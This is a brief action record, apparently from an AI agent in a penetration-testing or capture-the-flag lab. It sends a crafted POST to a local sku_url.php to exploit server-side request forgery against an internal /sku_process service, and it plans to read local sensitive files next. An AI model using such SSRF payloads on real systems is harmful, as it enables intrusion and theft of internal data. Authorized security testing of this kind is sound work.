# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试通过原始报文模式将POST body转发到/sku_process

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, send raw HTTP POST packet to /sku_process via SSRF with proper Content-Type and body","directly_call_identifier":"probe_sku_process_via_raw_packet","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"尝试通过原始报文模式将POST body转发到/sku_process","next_movements":[{"content":"探测 /sku_process 接口需要的 POST 参数或文件上传参数","id":"probe_sku_process_params","op":"doing"},{"content":"尝试通过 sku_url.php 访问本地敏感文件，确认 SSRF 能否读取本地文件","id":"test_local_file_ssrf","op":"doing"}]}
```

